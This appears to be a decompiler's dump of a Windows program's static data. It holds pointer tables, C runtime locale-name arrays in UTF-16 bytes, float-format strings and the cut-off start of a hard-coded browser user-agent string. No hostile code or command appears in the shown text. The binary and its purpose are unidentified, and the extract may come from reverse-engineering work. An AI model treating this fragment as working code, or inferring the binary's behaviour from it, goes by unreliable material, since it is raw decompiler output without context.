  (int)(void *)&byte_410648, 171, (int)(void *)&byte_40fcb8, 65, (int)(void *)&byte_410654, 139, (int)(void *)&byte_40fae8, 7, 
  (int)(void *)&byte_410664, 74, (int)(void *)&byte_40faf0, 8, (int)(void *)&byte_410670, 163, (int)(void *)&byte_41067c, 205, 
  (int)(void *)&byte_410688, 172, (int)(void *)&byte_410694, 201, (int)(void *)&byte_4106a0, 146, (int)(void *)&byte_4106ac, 186, 
  (int)(void *)&byte_4106b8, 197, (int)(void *)&byte_4106c4, 180, (int)(void *)&byte_4106d0, 214, (int)(void *)&byte_4106dc, 208, 
  (int)(void *)&byte_4106e8, 75, (int)(void *)&byte_4106f4, 192, (int)(void *)&byte_410700, 211, (int)(void *)&byte_40faf8, 9, 
  (int)(void *)&byte_41070c, 209, (int)(void *)&byte_410718, 221, (int)(void *)&byte_410724, 215, (int)(void *)&byte_410730, 202, 
  (int)(void *)&byte_41073c, 181, (int)(void *)&byte_410748, 193, (int)(void *)&byte_410754, 212, (int)(void *)&byte_410760, 164, 
  (int)(void *)&byte_41076c, 173, (int)(void *)&byte_410778, 223, (int)(void *)&byte_410784, 147, (int)(void *)&byte_410790, 224, 
  (int)(void *)&byte_41079c, 187, (int)(void *)&byte_4107a8, 206, (int)(void *)&byte_4107b4, 225, (int)(void *)&byte_4107c0, 219, 
  (int)(void *)&byte_4107cc, 222, (int)(void *)&byte_4107d8, 217, (int)(void *)&byte_4107e4, 198, (int)(void *)&byte_40fbc8, 35, 
  (int)(void *)&byte_4107f0, 101, (int)(void *)&byte_40fc00, 42, (int)(void *)&byte_4107fc, 108, (int)(void *)&byte_40fbe0, 38, 
  (int)(void *)&byte_410808, 104, (int)(void *)&byte_40fb00, 10, (int)(void *)&byte_410814, 76, (int)(void *)&byte_40fc20, 46, 
  (int)(void *)&byte_410820, 115, (int)(void *)&byte_40fb08, 11, (int)(void *)&byte_41082c, 148, (int)(void *)&byte_410838, 165, 
  (int)(void *)&byte_410844, 174, (int)(void *)&byte_410850, 77, (int)(void *)&byte_41085c, 182, (int)(void *)&byte_410868, 188, 
  (int)(void *)&byte_40fca0, 62, (int)(void *)&byte_410874, 136, (int)(void *)&byte_40fc68, 55, (int)(void *)&byte_410880, 127, 
  (int)(void *)&byte_40fb10, 12, (int)(void *)&byte_41088c, 78, (int)(void *)&byte_40fc28, 47, (int)(void *)&byte_410898, 116, 
  (int)(void *)&byte_40fb70, 24, (int)(void *)&byte_4108a4, 175, (int)(void *)&byte_4108b0, 90, (int)(void *)&byte_40fb18, 13, 
  (int)(void *)&byte_4108bc, 79, (int)(void *)&byte_40fbf0, 40, (int)(void *)&byte_4108c8, 106, (int)(void *)&byte_40fba8, 31, 
  (int)(void *)&byte_4108d4, 97, (int)(void *)&byte_40fb20, 14, (int)(void *)&byte_4108e0, 80, (int)(void *)&byte_40fb28, 15, 
  (int)(void *)&byte_4108ec, 149, (int)(void *)&byte_4108f8, 81, (int)(void *)&byte_40fb30, 16, (int)(void *)&byte_410904, 82, 
  (int)(void *)&byte_40fc18, 45, (int)(void *)&byte_410910, 114, (int)(void *)&byte_40fc38, 49, (int)(void *)&byte_41091c, 120, 
  (int)(void *)&byte_40fc80, 58, (int)(void *)&byte_410928, 130, (int)(void *)&byte_40fb38, 17, (int)(void *)&byte_40fca8, 63, 
  (int)(void *)&byte_410934, 137, (int)(void *)&byte_410944, 83, (int)(void *)&byte_40fc40, 50, (int)(void *)&byte_410950, 121, 
  (int)(void *)&byte_40fbd8, 37, (int)(void *)&byte_41095c, 103, (int)(void *)&byte_40fbd0, 36, (int)(void *)&byte_410968, 102, 
  (int)(void *)&byte_410974, 142, (int)(void *)&byte_40fc08, 43, (int)(void *)&byte_410980, 109, (int)(void *)&byte_41098c, 131, 
  (int)(void *)&byte_40fc98, 61, (int)(void *)&byte_410998, 134, (int)(void *)&byte_40fc88, 59, (int)(void *)&byte_4109a4, 132, 
  (int)(void *)&byte_40fc30, 48, (int)(void *)&byte_4109b0, 157, (int)(void *)&byte_4109bc, 119, (int)(void *)&byte_4109c8, 117, 
  (int)(void *)&byte_4109d4, 85, (int)(void *)&byte_40fb40, 18, (int)(void *)&byte_4109e0, 150, (int)(void *)&byte_4109ec, 84, 
  (int)(void *)&byte_4109f8, 151, (int)(void *)&byte_40fb48, 19, (int)(void *)&byte_410a04, 141, (int)(void *)&byte_40fc60, 54, 
  (int)(void *)&byte_410a10, 126, (int)(void *)&byte_40fb50, 20, (int)(void *)&byte_410a1c, 86, (int)(void *)&byte_40fb58, 21, 
  (int)(void *)&byte_410a28, 87, (int)(void *)&byte_410a34, 152, (int)(void *)&byte_410a40, 140, (int)(void *)&byte_410a50, 159, 
  (int)(void *)&byte_410a60, 168, (int)(void *)&byte_40fb60, 22, (int)(void *)&byte_410a70, 88, (int)(void *)&byte_40fb68, 23, 
  (int)(void *)&byte_410a7c, 89, (int)(void *)&byte_40fc90, 60, (int)(void *)&byte_410a88, 133, (int)(void *)&byte_410a94, 167, 
  (int)(void *)&byte_410aa0, 118, (int)(void *)&byte_410aac, 156, (int)(void *)&byte_40fb78, 25, (int)(void *)&byte_410ab8, 91, 
  (int)(void *)&byte_40fbc0, 34, (int)(void *)&byte_410ac4, 100, (int)(void *)&byte_410ad0, 190, (int)(void *)&byte_410ae0, 195, 
  (int)(void *)&byte_410af0, 176, (int)(void *)&byte_410b00, 184, (int)(void *)&byte_410b10, 203, (int)(void *)&byte_410b20, 199, 
  (int)(void *)&byte_40fb80, 26, (int)(void *)&byte_410b30, 92, (int)(void *)&byte_4104a8, 227, (int)(void *)&byte_410b3c, 194, 
  (int)(void *)&byte_410b54, 189, (int)(void *)&byte_410b6c, 166, (int)(void *)&byte_410b84, 153, (int)(void *)&byte_40fb88, 27, 
  (int)(void *)&byte_410b9c, 154, (int)(void *)&byte_410ba8, 93, (int)(void *)&byte_40fc48, 51, (int)(void *)&byte_410bb4, 122, 
  (int)(void *)&byte_40fcb0, 64, (int)(void *)&byte_410bc0, 138, (int)(void *)&byte_40fc70, 56, (int)(void *)&byte_410bd0, 128, 
  (int)(void *)&byte_40fc78, 57, (int)(void *)&byte_410bdc, 129, (int)(void *)&byte_40fb90, 28, (int)(void *)&byte_410be8, 94, 
  (int)(void *)&byte_410bf4, 110, (int)(void *)&byte_40fb98, 29, (int)(void *)&byte_410c00, 95, (int)(void *)&byte_40fc58, 53, 
  (int)(void *)&byte_410c0c, 124, (int)(void *)&byte_40fbb0, 32, (int)(void *)&byte_410c18, 98, (int)(void *)&byte_40fba0, 30, 
  (int)(void *)&byte_410c24, 96, (int)(void *)&byte_40fc50, 52, (int)(void *)&byte_410c30, 158, (int)(void *)&byte_410c48, 123, 
  (int)(void *)&byte_40fbe8, 39, (int)(void *)&byte_410c60, 105, (int)(void *)&byte_410c6c, 111, (int)(void *)&byte_410c78, 3, 
  (int)(void *)&byte_410c88, 226, (int)(void *)&byte_410c98, 144, (int)(void *)&byte_410ca4, 161, (int)(void *)&byte_410cb0, 178, 
  (int)(void *)&byte_410cbc, 170, (int)(void *)&byte_410cc8, 70, (int)(void *)&byte_410cd4, 112},
  {97, 0, 114},
  {98, 0, 103},
  {99, 0, 97},
  {122, 0, 104, 0, 45, 0, 67, 0, 72, 0, 83},
  {99, 0, 115},
  {100, 0, 97},
  {100, 0, 101},
  {101, 0, 108},
  {101, 0, 110},
  {101, 0, 115},
  {102, 0, 105},
  {102, 0, 114},
  {104, 0, 101},
  {104, 0, 117},
  {105, 0, 115},
  {105, 0, 116},
  {106, 0, 97},
  {107, 0, 111},
  {110, 0, 108},
  {110, 0, 111},
  {112, 0, 108},
  {112, 0, 116},
  {114, 0, 111},
  {114, 0, 117},
  {104, 0, 114},
  {115, 0, 107},
  {115, 0, 113},
  {115, 0, 118},
  {116, 0, 104},
  {116, 0, 114},
  {117, 0, 114},
  {105, 0, 100},
  {117, 0, 107},
  {98, 0, 101},
  {115, 0, 108},
  {101, 0, 116},
  {108, 0, 118},
  {108, 0, 116},
  {102, 0, 97},
  {118, 0, 105},
  {104, 0, 121},
  {97, 0, 122},
  {101, 0, 117},
  {109, 0, 107},
  {97, 0, 102},
  {107, 0, 97},
  {102, 0, 111},
  {104, 0, 105},
  {109, 0, 115},
  {107, 0, 107},
  {107, 0, 121},
  {115, 0, 119},
  {117, 0, 122},
  {116, 0, 116},
  {112, 0, 97},
  {103, 0, 117},
  {116, 0, 97},
  {116, 0, 101},
  {107, 0, 110},
  {109, 0, 114},
  {115, 0, 97},
  {109, 0, 110},
  {103, 0, 108},
  {107, 0, 111, 0, 107},
  {115, 0, 121, 0, 114},
  {100, 0, 105, 0, 118},
  {0},
  {97, 0, 114, 0, 45, 0, 83, 0, 65},
  {98, 0, 103, 0, 45, 0, 66, 0, 71},
  {99, 0, 97, 0, 45, 0, 69, 0, 83},
  {99, 0, 115, 0, 45, 0, 67, 0, 90},
  {100, 0, 97, 0, 45, 0, 68, 0, 75},
  {100, 0, 101, 0, 45, 0, 68, 0, 69},
  {101, 0, 108, 0, 45, 0, 71, 0, 82},
  {102, 0, 105, 0, 45, 0, 70, 0, 73},
  {102, 0, 114, 0, 45, 0, 70, 0, 82},
  {104, 0, 101, 0, 45, 0, 73, 0, 76},
  {104, 0, 117, 0, 45, 0, 72, 0, 85},
  {105, 0, 115, 0, 45, 0, 73, 0, 83},
  {105, 0, 116, 0, 45, 0, 73, 0, 84},
  {110, 0, 108, 0, 45, 0, 78, 0, 76},
  {110, 0, 98, 0, 45, 0, 78, 0, 79},
  {112, 0, 108, 0, 45, 0, 80, 0, 76},
  {112, 0, 116, 0, 45, 0, 66, 0, 82},
  {114, 0, 111, 0, 45, 0, 82, 0, 79},
  {114, 0, 117, 0, 45, 0, 82, 0, 85},
  {104, 0, 114, 0, 45, 0, 72, 0, 82},
  {115, 0, 107, 0, 45, 0, 83, 0, 75},
  {115, 0, 113, 0, 45, 0, 65, 0, 76},
  {115, 0, 118, 0, 45, 0, 83, 0, 69},
  {116, 0, 104, 0, 45, 0, 84, 0, 72},
  {116, 0, 114, 0, 45, 0, 84, 0, 82},
  {117, 0, 114, 0, 45, 0, 80, 0, 75},
  {105, 0, 100, 0, 45, 0, 73, 0, 68},
  {117, 0, 107, 0, 45, 0, 85, 0, 65},
  {98, 0, 101, 0, 45, 0, 66, 0, 89},
  {115, 0, 108, 0, 45, 0, 83, 0, 73},
  {101, 0, 116, 0, 45, 0, 69, 0, 69},
  {108, 0, 118, 0, 45, 0, 76, 0, 86},
  {108, 0, 116, 0, 45, 0, 76, 0, 84},
  {102, 0, 97, 0, 45, 0, 73, 0, 82},
  {118, 0, 105, 0, 45, 0, 86, 0, 78},
  {104, 0, 121, 0, 45, 0, 65, 0, 77},
  {97, 0, 122, 0, 45, 0, 65, 0, 90, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {101, 0, 117, 0, 45, 0, 69, 0, 83},
  {109, 0, 107, 0, 45, 0, 77, 0, 75},
  {116, 0, 110, 0, 45, 0, 90, 0, 65},
  {120, 0, 104, 0, 45, 0, 90, 0, 65},
  {122, 0, 117, 0, 45, 0, 90, 0, 65},
  {97, 0, 102, 0, 45, 0, 90, 0, 65},
  {107, 0, 97, 0, 45, 0, 71, 0, 69},
  {102, 0, 111, 0, 45, 0, 70, 0, 79},
  {104, 0, 105, 0, 45, 0, 73, 0, 78},
  {109, 0, 116, 0, 45, 0, 77, 0, 84},
  {115, 0, 101, 0, 45, 0, 78, 0, 79},
  {109, 0, 115, 0, 45, 0, 77, 0, 89},
  {107, 0, 107, 0, 45, 0, 75, 0, 90},
  {107, 0, 121, 0, 45, 0, 75, 0, 71},
  {115, 0, 119, 0, 45, 0, 75, 0, 69},
  {117, 0, 122, 0, 45, 0, 85, 0, 90, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {116, 0, 116, 0, 45, 0, 82, 0, 85},
  {98, 0, 110, 0, 45, 0, 73, 0, 78},
  {112, 0, 97, 0, 45, 0, 73, 0, 78},
  {103, 0, 117, 0, 45, 0, 73, 0, 78},
  {116, 0, 97, 0, 45, 0, 73, 0, 78},
  {116, 0, 101, 0, 45, 0, 73, 0, 78},
  {107, 0, 110, 0, 45, 0, 73, 0, 78},
  {109, 0, 108, 0, 45, 0, 73, 0, 78},
  {109, 0, 114, 0, 45, 0, 73, 0, 78},
  {115, 0, 97, 0, 45, 0, 73, 0, 78},
  {109, 0, 110, 0, 45, 0, 77, 0, 78},
  {99, 0, 121, 0, 45, 0, 71, 0, 66},
  {103, 0, 108, 0, 45, 0, 69, 0, 83},
  {107, 0, 111, 0, 107, 0, 45, 0, 73, 0, 78},
  {115, 0, 121, 0, 114, 0, 45, 0, 83, 0, 89},
  {100, 0, 105, 0, 118, 0, 45, 0, 77, 0, 86},
  {113, 0, 117, 0, 122, 0, 45, 0, 66, 0, 79},
  {110, 0, 115, 0, 45, 0, 90, 0, 65},
  {109, 0, 105, 0, 45, 0, 78, 0, 90},
  {97, 0, 114, 0, 45, 0, 73, 0, 81},
  {100, 0, 101, 0, 45, 0, 67, 0, 72},
  {101, 0, 110, 0, 45, 0, 71, 0, 66},
  {101, 0, 115, 0, 45, 0, 77, 0, 88},
  {102, 0, 114, 0, 45, 0, 66, 0, 69},
  {105, 0, 116, 0, 45, 0, 67, 0, 72},
  {110, 0, 108, 0, 45, 0, 66, 0, 69},
  {110, 0, 110, 0, 45, 0, 78, 0, 79},
  {112, 0, 116, 0, 45, 0, 80, 0, 84},
  {115, 0, 114, 0, 45, 0, 83, 0, 80, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {115, 0, 118, 0, 45, 0, 70, 0, 73},
  {97, 0, 122, 0, 45, 0, 65, 0, 90, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {115, 0, 101, 0, 45, 0, 83, 0, 69},
  {109, 0, 115, 0, 45, 0, 66, 0, 78},
  {117, 0, 122, 0, 45, 0, 85, 0, 90, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {113, 0, 117, 0, 122, 0, 45, 0, 69, 0, 67},
  {97, 0, 114, 0, 45, 0, 69, 0, 71},
  {122, 0, 104, 0, 45, 0, 72, 0, 75},
  {100, 0, 101, 0, 45, 0, 65, 0, 84},
  {101, 0, 110, 0, 45, 0, 65, 0, 85},
  {101, 0, 115, 0, 45, 0, 69, 0, 83},
  {102, 0, 114, 0, 45, 0, 67, 0, 65},
  {115, 0, 114, 0, 45, 0, 83, 0, 80, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {115, 0, 101, 0, 45, 0, 70, 0, 73},
  {113, 0, 117, 0, 122, 0, 45, 0, 80, 0, 69},
  {97, 0, 114, 0, 45, 0, 76, 0, 89},
  {122, 0, 104, 0, 45, 0, 83, 0, 71},
  {100, 0, 101, 0, 45, 0, 76, 0, 85},
  {101, 0, 110, 0, 45, 0, 67, 0, 65},
  {101, 0, 115, 0, 45, 0, 71, 0, 84},
  {102, 0, 114, 0, 45, 0, 67, 0, 72},
  {104, 0, 114, 0, 45, 0, 66, 0, 65},
  {115, 0, 109, 0, 106, 0, 45, 0, 78, 0, 79},
  {97, 0, 114, 0, 45, 0, 68, 0, 90},
  {122, 0, 104, 0, 45, 0, 77, 0, 79},
  {100, 0, 101, 0, 45, 0, 76, 0, 73},
  {101, 0, 110, 0, 45, 0, 78, 0, 90},
  {101, 0, 115, 0, 45, 0, 67, 0, 82},
  {102, 0, 114, 0, 45, 0, 76, 0, 85},
  {98, 0, 115, 0, 45, 0, 66, 0, 65, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {115, 0, 109, 0, 106, 0, 45, 0, 83, 0, 69},
  {97, 0, 114, 0, 45, 0, 77, 0, 65},
  {101, 0, 110, 0, 45, 0, 73, 0, 69},
  {101, 0, 115, 0, 45, 0, 80, 0, 65},
  {102, 0, 114, 0, 45, 0, 77, 0, 67},
  {115, 0, 114, 0, 45, 0, 66, 0, 65, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {115, 0, 109, 0, 97, 0, 45, 0, 78, 0, 79},
  {97, 0, 114, 0, 45, 0, 84, 0, 78},
  {101, 0, 110, 0, 45, 0, 90, 0, 65},
  {101, 0, 115, 0, 45, 0, 68, 0, 79},
  {115, 0, 114, 0, 45, 0, 66, 0, 65, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {115, 0, 109, 0, 97, 0, 45, 0, 83, 0, 69},
  {97, 0, 114, 0, 45, 0, 79, 0, 77},
  {101, 0, 110, 0, 45, 0, 74, 0, 77},
  {101, 0, 115, 0, 45, 0, 86, 0, 69},
  {115, 0, 109, 0, 115, 0, 45, 0, 70, 0, 73},
  {97, 0, 114, 0, 45, 0, 89, 0, 69},
  {101, 0, 110, 0, 45, 0, 67, 0, 66},
  {101, 0, 115, 0, 45, 0, 67, 0, 79},
  {115, 0, 109, 0, 110, 0, 45, 0, 70, 0, 73},
  {97, 0, 114, 0, 45, 0, 83, 0, 89},
  {101, 0, 110, 0, 45, 0, 66, 0, 90},
  {101, 0, 115, 0, 45, 0, 80, 0, 69},
  {97, 0, 114, 0, 45, 0, 74, 0, 79},
  {101, 0, 110, 0, 45, 0, 84, 0, 84},
  {101, 0, 115, 0, 45, 0, 65, 0, 82},
  {97, 0, 114, 0, 45, 0, 76, 0, 66},
  {101, 0, 110, 0, 45, 0, 90, 0, 87},
  {101, 0, 115, 0, 45, 0, 69, 0, 67},
  {97, 0, 114, 0, 45, 0, 75, 0, 87},
  {101, 0, 110, 0, 45, 0, 80, 0, 72},
  {101, 0, 115, 0, 45, 0, 67, 0, 76},
  {97, 0, 114, 0, 45, 0, 65, 0, 69},
  {101, 0, 115, 0, 45, 0, 85, 0, 89},
  {97, 0, 114, 0, 45, 0, 66, 0, 72},
  {101, 0, 115, 0, 45, 0, 80, 0, 89},
  {97, 0, 114, 0, 45, 0, 81, 0, 65},
  {101, 0, 115, 0, 45, 0, 66, 0, 79},
  {101, 0, 115, 0, 45, 0, 83, 0, 86},
  {101, 0, 115, 0, 45, 0, 72, 0, 78},
  {101, 0, 115, 0, 45, 0, 78, 0, 73},
  {101, 0, 115, 0, 45, 0, 80, 0, 82},
  {122, 0, 104, 0, 45, 0, 67, 0, 72, 0, 84},
  {115, 0, 114},
  {97, 0, 102, 0, 45, 0, 122, 0, 97},
  {97, 0, 114, 0, 45, 0, 97, 0, 101},
  {97, 0, 114, 0, 45, 0, 98, 0, 104},
  {97, 0, 114, 0, 45, 0, 100, 0, 122},
  {97, 0, 114, 0, 45, 0, 101, 0, 103},
  {97, 0, 114, 0, 45, 0, 105, 0, 113},
  {97, 0, 114, 0, 45, 0, 106, 0, 111},
  {97, 0, 114, 0, 45, 0, 107, 0, 119},
  {97, 0, 114, 0, 45, 0, 108, 0, 98},
  {97, 0, 114, 0, 45, 0, 108, 0, 121},
  {97, 0, 114, 0, 45, 0, 109, 0, 97},
  {97, 0, 114, 0, 45, 0, 111, 0, 109},
  {97, 0, 114, 0, 45, 0, 113, 0, 97},
  {97, 0, 114, 0, 45, 0, 115, 0, 97},
  {97, 0, 114, 0, 45, 0, 115, 0, 121},
  {97, 0, 114, 0, 45, 0, 116, 0, 110},
  {97, 0, 114, 0, 45, 0, 121, 0, 101},
  {97, 0, 122, 0, 45, 0, 97, 0, 122, 0, 45, 0, 99, 0, 121, 0, 114, 0, 108},
  {97, 0, 122, 0, 45, 0, 97, 0, 122, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {98, 0, 101, 0, 45, 0, 98, 0, 121},
  {98, 0, 103, 0, 45, 0, 98, 0, 103},
  {98, 0, 110, 0, 45, 0, 105, 0, 110},
  {98, 0, 115, 0, 45, 0, 98, 0, 97, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {99, 0, 97, 0, 45, 0, 101, 0, 115},
  {99, 0, 115, 0, 45, 0, 99, 0, 122},
  {99, 0, 121, 0, 45, 0, 103, 0, 98},
  {100, 0, 97, 0, 45, 0, 100, 0, 107},
  {100, 0, 101, 0, 45, 0, 97, 0, 116},
  {100, 0, 101, 0, 45, 0, 99, 0, 104},
  {100, 0, 101, 0, 45, 0, 100, 0, 101},
  {100, 0, 101, 0, 45, 0, 108, 0, 105},
  {100, 0, 101, 0, 45, 0, 108, 0, 117},
  {100, 0, 105, 0, 118, 0, 45, 0, 109, 0, 118},
  {101, 0, 108, 0, 45, 0, 103, 0, 114},
  {101, 0, 110, 0, 45, 0, 97, 0, 117},
  {101, 0, 110, 0, 45, 0, 98, 0, 122},
  {101, 0, 110, 0, 45, 0, 99, 0, 97},
  {101, 0, 110, 0, 45, 0, 99, 0, 98},
  {101, 0, 110, 0, 45, 0, 103, 0, 98},
  {101, 0, 110, 0, 45, 0, 105, 0, 101},
  {101, 0, 110, 0, 45, 0, 106, 0, 109},
  {101, 0, 110, 0, 45, 0, 110, 0, 122},
  {101, 0, 110, 0, 45, 0, 112, 0, 104},
  {101, 0, 110, 0, 45, 0, 116, 0, 116},
  {101, 0, 110, 0, 45, 0, 117, 0, 115},
  {101, 0, 110, 0, 45, 0, 122, 0, 97},
  {101, 0, 110, 0, 45, 0, 122, 0, 119},
  {101, 0, 115, 0, 45, 0, 97, 0, 114},
  {101, 0, 115, 0, 45, 0, 98, 0, 111},
  {101, 0, 115, 0, 45, 0, 99, 0, 108},
  {101, 0, 115, 0, 45, 0, 99, 0, 111},
  {101, 0, 115, 0, 45, 0, 99, 0, 114},
  {101, 0, 115, 0, 45, 0, 100, 0, 111},
  {101, 0, 115, 0, 45, 0, 101, 0, 99},
  {101, 0, 115, 0, 45, 0, 101, 0, 115},
  {101, 0, 115, 0, 45, 0, 103, 0, 116},
  {101, 0, 115, 0, 45, 0, 104, 0, 110},
  {101, 0, 115, 0, 45, 0, 109, 0, 120},
  {101, 0, 115, 0, 45, 0, 110, 0, 105},
  {101, 0, 115, 0, 45, 0, 112, 0, 97},
  {101, 0, 115, 0, 45, 0, 112, 0, 101},
  {101, 0, 115, 0, 45, 0, 112, 0, 114},
  {101, 0, 115, 0, 45, 0, 112, 0, 121},
  {101, 0, 115, 0, 45, 0, 115, 0, 118},
  {101, 0, 115, 0, 45, 0, 117, 0, 121},
  {101, 0, 115, 0, 45, 0, 118, 0, 101},
  {101, 0, 116, 0, 45, 0, 101, 0, 101},
  {101, 0, 117, 0, 45, 0, 101, 0, 115},
  {102, 0, 97, 0, 45, 0, 105, 0, 114},
  {102, 0, 105, 0, 45, 0, 102, 0, 105},
  {102, 0, 111, 0, 45, 0, 102, 0, 111},
  {102, 0, 114, 0, 45, 0, 98, 0, 101},
  {102, 0, 114, 0, 45, 0, 99, 0, 97},
  {102, 0, 114, 0, 45, 0, 99, 0, 104},
  {102, 0, 114, 0, 45, 0, 102, 0, 114},
  {102, 0, 114, 0, 45, 0, 108, 0, 117},
  {102, 0, 114, 0, 45, 0, 109, 0, 99},
  {103, 0, 108, 0, 45, 0, 101, 0, 115},
  {103, 0, 117, 0, 45, 0, 105, 0, 110},
  {104, 0, 101, 0, 45, 0, 105, 0, 108},
  {104, 0, 105, 0, 45, 0, 105, 0, 110},
  {104, 0, 114, 0, 45, 0, 98, 0, 97},
  {104, 0, 114, 0, 45, 0, 104, 0, 114},
  {104, 0, 117, 0, 45, 0, 104, 0, 117},
  {104, 0, 121, 0, 45, 0, 97, 0, 109},
  {105, 0, 100, 0, 45, 0, 105, 0, 100},
  {105, 0, 115, 0, 45, 0, 105, 0, 115},
  {105, 0, 116, 0, 45, 0, 99, 0, 104},
  {105, 0, 116, 0, 45, 0, 105, 0, 116},
  {106, 0, 97, 0, 45, 0, 106, 0, 112},
  {107, 0, 97, 0, 45, 0, 103, 0, 101},
  {107, 0, 107, 0, 45, 0, 107, 0, 122},
  {107, 0, 110, 0, 45, 0, 105, 0, 110},
  {107, 0, 111, 0, 107, 0, 45, 0, 105, 0, 110},
  {107, 0, 111, 0, 45, 0, 107, 0, 114},
  {107, 0, 121, 0, 45, 0, 107, 0, 103},
  {108, 0, 116, 0, 45, 0, 108, 0, 116},
  {108, 0, 118, 0, 45, 0, 108, 0, 118},
  {109, 0, 105, 0, 45, 0, 110, 0, 122},
  {109, 0, 107, 0, 45, 0, 109, 0, 107},
  {109, 0, 108, 0, 45, 0, 105, 0, 110},
  {109, 0, 110, 0, 45, 0, 109, 0, 110},
  {109, 0, 114, 0, 45, 0, 105, 0, 110},
  {109, 0, 115, 0, 45, 0, 98, 0, 110},
  {109, 0, 115, 0, 45, 0, 109, 0, 121},
  {109, 0, 116, 0, 45, 0, 109, 0, 116},
  {110, 0, 98, 0, 45, 0, 110, 0, 111},
  {110, 0, 108, 0, 45, 0, 98, 0, 101},
  {110, 0, 108, 0, 45, 0, 110, 0, 108},
  {110, 0, 110, 0, 45, 0, 110, 0, 111},
  {110, 0, 115, 0, 45, 0, 122, 0, 97},
  {112, 0, 97, 0, 45, 0, 105, 0, 110},
  {112, 0, 108, 0, 45, 0, 112, 0, 108},
  {112, 0, 116, 0, 45, 0, 98, 0, 114},
  {112, 0, 116, 0, 45, 0, 112, 0, 116},
  {113, 0, 117, 0, 122, 0, 45, 0, 98, 0, 111},
  {113, 0, 117, 0, 122, 0, 45, 0, 101, 0, 99},
  {113, 0, 117, 0, 122, 0, 45, 0, 112, 0, 101},
  {114, 0, 111, 0, 45, 0, 114, 0, 111},
  {114, 0, 117, 0, 45, 0, 114, 0, 117},
  {115, 0, 97, 0, 45, 0, 105, 0, 110},
  {115, 0, 101, 0, 45, 0, 102, 0, 105},
  {115, 0, 101, 0, 45, 0, 110, 0, 111},
  {115, 0, 101, 0, 45, 0, 115, 0, 101},
  {115, 0, 107, 0, 45, 0, 115, 0, 107},
  {115, 0, 108, 0, 45, 0, 115, 0, 105},
  {115, 0, 109, 0, 97, 0, 45, 0, 110, 0, 111},
  {115, 0, 109, 0, 97, 0, 45, 0, 115, 0, 101},
  {115, 0, 109, 0, 106, 0, 45, 0, 110, 0, 111},
  {115, 0, 109, 0, 106, 0, 45, 0, 115, 0, 101},
  {115, 0, 109, 0, 110, 0, 45, 0, 102, 0, 105},
  {115, 0, 109, 0, 115, 0, 45, 0, 102, 0, 105},
  {115, 0, 113, 0, 45, 0, 97, 0, 108},
  {115, 0, 114, 0, 45, 0, 98, 0, 97, 0, 45, 0, 99, 0, 121, 0, 114, 0, 108},
  {115, 0, 114, 0, 45, 0, 98, 0, 97, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {115, 0, 114, 0, 45, 0, 115, 0, 112, 0, 45, 0, 99, 0, 121, 0, 114, 0, 108},
  {115, 0, 114, 0, 45, 0, 115, 0, 112, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {115, 0, 118, 0, 45, 0, 102, 0, 105},
  {115, 0, 118, 0, 45, 0, 115, 0, 101},
  {115, 0, 119, 0, 45, 0, 107, 0, 101},
  {115, 0, 121, 0, 114, 0, 45, 0, 115, 0, 121},
  {116, 0, 97, 0, 45, 0, 105, 0, 110},
  {116, 0, 101, 0, 45, 0, 105, 0, 110},
  {116, 0, 104, 0, 45, 0, 116, 0, 104},
  {116, 0, 110, 0, 45, 0, 122, 0, 97},
  {116, 0, 114, 0, 45, 0, 116, 0, 114},
  {116, 0, 116, 0, 45, 0, 114, 0, 117},
  {117, 0, 107, 0, 45, 0, 117, 0, 97},
  {117, 0, 114, 0, 45, 0, 112, 0, 107},
  {117, 0, 122, 0, 45, 0, 117, 0, 122, 0, 45, 0, 99, 0, 121, 0, 114, 0, 108},
  {117, 0, 122, 0, 45, 0, 117, 0, 122, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {118, 0, 105, 0, 45, 0, 118, 0, 110},
  {120, 0, 104, 0, 45, 0, 122, 0, 97},
  {122, 0, 104, 0, 45, 0, 99, 0, 104, 0, 115},
  {122, 0, 104, 0, 45, 0, 99, 0, 104, 0, 116},
  {122, 0, 104, 0, 45, 0, 99, 0, 110},
  {122, 0, 104, 0, 45, 0, 104, 0, 107},
  {122, 0, 104, 0, 45, 0, 109, 0, 111},
  {122, 0, 104, 0, 45, 0, 115, 0, 103},
  {122, 0, 104, 0, 45, 0, 116, 0, 119},
  {122, 0, 117, 0, 45, 0, 122, 0, 97, 0, 0, 0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 
  27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 
  62, 63, 64, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90, 91, 92, 93, 94, 95, 96, 
  97, 98, 99, 100, 101, 102, 103, 104, 105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 123, 124, 125, 
  126, 127},
  {67, 0, 79, 0, 78, 0, 79, 0, 85, 0, 84, 0, 36, 0, 0, 0, 65, 0, 0, 0, 23},
  {(void *)sub_4089d4},
  {101, 43, 48, 48, 48, 0, 0, 0, 49, 35, 83, 78, 65, 78, 0, 0, 49, 35, 73, 78, 68, 0, 0, 0, 49, 35, 73, 78, 70, 0, 0, 0, 49, 35, 81, 78, 65, 78, 
  0, 0, 77, 111, 122, 105, 108, 108, 97, 47, 53, 46, 48, 32, 40, 87, 105, 110, 100, 111, 119, 115, 32, 78, 84, 32, 54, 46, 49, 59, 32, 87, 79, 
